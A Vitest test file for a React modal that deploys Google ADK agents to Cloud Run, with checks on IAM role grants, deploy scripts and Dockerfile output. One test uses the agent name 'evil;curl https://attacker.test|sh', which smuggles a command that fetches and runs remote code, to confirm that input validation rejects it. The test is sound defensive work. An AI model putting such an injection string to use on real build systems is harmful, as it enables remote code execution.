/**
 * Copyright 2024 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

import React from 'react';
import { render, screen, waitFor, fireEvent } from '@testing-library/react';
import { describe, it, expect, vi, beforeEach } from 'vitest';
import JSZip from 'jszip';
import AgentDeploymentModal from './AgentDeploymentModal';
import { getReasoningEngineDeployScript } from './deploymentScripts';
import * as api from '../../services/apiService';

vi.mock('../../services/apiService', () => ({
  getProject: vi.fn(),
  listBuckets: vi.fn(),
  getProjectIamPolicy: vi.fn(),
  setProjectIamPolicy: vi.fn(),
  uploadFileToGcs: vi.fn(),
  createCloudBuild: vi.fn(),
}));

describe('AgentDeploymentModal & deploymentScripts', () => {
  const defaultProps = {
    isOpen: true,
    onClose: vi.fn(),
    agentName: 'GCP_Logs_Reader',
    files: [
      { name: 'agent.py', content: 'from google.adk.agents import Agent\nroot_agent = Agent(name="test")' },
      { name: 'requirements.txt', content: 'google-adk>=0.1.0\n' },
    ],
    projectNumber: '471216644420',
    initialBucket: 'staging_ge_no_vpc_sc',
  };

  beforeEach(() => {
    vi.clearAllMocks();
    vi.mocked(api.getProject).mockResolvedValue({
      projectId: 'ge2-no-vpc-sc',
      projectNumber: '471216644420',
      name: 'ge2-no-vpc-sc',
    });
    vi.mocked(api.listBuckets).mockResolvedValue({
      items: [{ id: 'staging_ge_no_vpc_sc', name: 'staging_ge_no_vpc_sc' }],
    });
  });

  it('flags roles/storage.admin as missing when service accounts only have roles/storage.objectViewer', async () => {
    vi.mocked(api.getProjectIamPolicy).mockResolvedValue({
      bindings: [
        {
          role: 'roles/aiplatform.user',
          members: [
            'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
            'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
          ],
        },
        {
          role: 'roles/storage.objectViewer',
          members: [
            'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
            'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
          ],
        },
      ],
    });

    render(<AgentDeploymentModal {...defaultProps} />);

    await waitFor(() => {
      expect(api.getProjectIamPolicy).toHaveBeenCalledWith('ge2-no-vpc-sc');
    });

    // Should auto-expand the permissions card and flag roles/storage.admin as missing on both SAs
    await waitFor(() => {
      expect(screen.getByText('Missing on Cloud Build SA:')).toBeInTheDocument();
      expect(screen.getByText('Missing on Compute SA:')).toBeInTheDocument();
      expect(screen.getAllByText('roles/storage.admin')).toHaveLength(2);
    });
  });

  it('grants missing roles via setProjectIamPolicy when Grant Missing Permissions is clicked', async () => {
    vi.mocked(api.getProjectIamPolicy)
      .mockResolvedValueOnce({
        bindings: [
          {
            role: 'roles/aiplatform.user',
            members: [
              'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
              'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
            ],
          },
        ],
      })
      .mockResolvedValueOnce({
        bindings: [
          {
            role: 'roles/aiplatform.user',
            members: [
              'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
              'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
            ],
          },
        ],
      })
      .mockResolvedValueOnce({
        bindings: [
          {
            role: 'roles/aiplatform.user',
            members: [
              'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
              'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
            ],
          },
          {
            role: 'roles/storage.admin',
            members: [
              'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
              'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
            ],
          },
        ],
      });

    vi.mocked(api.setProjectIamPolicy).mockResolvedValue({ bindings: [] });

    render(<AgentDeploymentModal {...defaultProps} />);

    const grantBtn = await screen.findByRole('button', {
      name: /Grant Missing Permissions/i,
    });
    fireEvent.click(grantBtn);

    await waitFor(() => {
      expect(api.setProjectIamPolicy).toHaveBeenCalledWith(
        'ge2-no-vpc-sc',
        expect.objectContaining({
          bindings: expect.arrayContaining([
            {
              role: 'roles/storage.admin',
              members: [
                'serviceAccount:471216644420@cloudbuild.gserviceaccount.com',
                'serviceAccount:471216644420-compute@developer.gserviceaccount.com',
              ],
            },
          ]),
        })
      );
    });

    await waitFor(() => {
      expect(screen.getByText('All permissions granted!')).toBeInTheDocument();
    });
  });

  it('generates deploy_re.py with dict env_vars and idempotent agent_engines.list() lookup', () => {
    const script = getReasoningEngineDeployScript('agent', 'root_agent', 'GCP_Logs_Reader');
    expect(script).toContain('env_vars = {}');
    expect(script).toContain('env_vars[key] = value');
    expect(script).not.toContain('env_vars.append(key)');
    expect(script).toContain('for existing in agent_engines.list():');
    expect(script).toContain('agent_engines.update(');
  });

  it('normalizes starter template underscores to hyphens for Cloud Run, strips google-antigravity, upgrades deps, and emits ASGI uvicorn Dockerfile', async () => {
    vi.mocked(api.getProjectIamPolicy).mockResolvedValue({ bindings: [] });
    vi.mocked(api.uploadFileToGcs).mockResolvedValue({});
    vi.mocked(api.createCloudBuild).mockResolvedValue({
      metadata: { build: { id: 'build-cloud-run-123' } },
    });

    const props = {
      ...defaultProps,
      agentName: 'GCP_Logs_Reader',
      files: [
        {
          name: 'agent.py',
          content: 'from google.adk.agents import Agent\nroot_agent = Agent(name="GCP_Logs_Reader")\n# to_a2a(',
        },
        {
          name: 'requirements.txt',
          content: 'google-antigravity==0.1.3\nmcp\n',
        },
      ],
    };

    render(<AgentDeploymentModal {...props} />);

    await waitFor(() => {
      expect(api.listBuckets).toHaveBeenCalledWith('ge2-no-vpc-sc');
    });

    const deployBtn = screen.getByRole('button', { name: /Launch Build & Deploy/i });
    fireEvent.click(deployBtn);

    await waitFor(() => {
      expect(api.uploadFileToGcs).toHaveBeenCalledTimes(1);
      expect(api.createCloudBuild).toHaveBeenCalledTimes(1);
    });

    // Verify Cloud Build config uses normalized Cloud Run service name (hyphens, not underscores)
    const buildConfig = vi.mocked(api.createCloudBuild).mock.calls[0][1] as {
      steps: Array<{ name: string; args: string[] }>;
    };
    const dockerBuildStep = buildConfig.steps[0];
    expect(dockerBuildStep.args.join(' ')).toContain(
      'us-central1-docker.pkg.dev/ge2-no-vpc-sc/cloud-run-source-deploy/gcp-logs-reader'
    );
    const gcloudStep = buildConfig.steps[2];
    expect(gcloudStep.args.join(' ')).toContain('gcloud run deploy gcp-logs-reader');

    // Inspect uploaded zip contents directly (FileReader avoids jsdom File.arrayBuffer gap)
    const uploadedFile = vi.mocked(api.uploadFileToGcs).mock.calls[0][2] as File;
    const arrayBuffer = await new Promise<ArrayBuffer>((resolve, reject) => {
      const reader = new FileReader();
      reader.onload = () => resolve(reader.result as ArrayBuffer);
      reader.onerror = () => reject(reader.error);
      reader.readAsArrayBuffer(uploadedFile);
    });
    const zip = await JSZip.loadAsync(arrayBuffer);

    const reqs = await zip.file('requirements.txt')?.async('string');
    expect(reqs).not.toContain('google-antigravity');
    expect(reqs).not.toContain('google-adk[eval]>=0.1.0');
    expect(reqs).toContain('google-adk[eval]>=2.15.0,<3.0.0');
    expect(reqs).toContain('mcp>=2.3.0');
    expect(reqs).toContain('a2a-sdk>=1.3.1');

    const dockerfile = await zip.file('Dockerfile')?.async('string');
    expect(dockerfile).toContain('FROM python:3.12-slim');
    expect(dockerfile).toContain('CMD ["uvicorn", "main:app", "--host", "0.0.0.0", "--port", "8080"]');
    expect(dockerfile).not.toContain('gunicorn');
  });

  it('rejects hostile shell-injection agent names before uploading or triggering Cloud Build', async () => {
    vi.mocked(api.getProjectIamPolicy).mockResolvedValue({ bindings: [] });

    const props = {
      ...defaultProps,
      agentName: 'evil;curl https://attacker.test|sh',
      files: [
        {
          name: 'agent.py',
          content: 'from google.adk.agents import Agent\nroot_agent = Agent(name="x")\n# to_a2a(',
        },
        { name: 'requirements.txt', content: 'google-adk[eval]>=2.15.0,<3.0.0\n' },
      ],
    };

    render(<AgentDeploymentModal {...props} />);

    await waitFor(() => {
      expect(api.listBuckets).toHaveBeenCalledWith('ge2-no-vpc-sc');
    });

    const deployBtn = screen.getByRole('button', { name: /Launch Build & Deploy/i });
    fireEvent.click(deployBtn);

    await waitFor(() => {
      expect(
        screen.getAllByText(/not a valid Google Cloud resource name/i).length
      ).toBeGreaterThan(0);
    });
    expect(api.uploadFileToGcs).not.toHaveBeenCalled();
    expect(api.createCloudBuild).not.toHaveBeenCalled();
  });
});
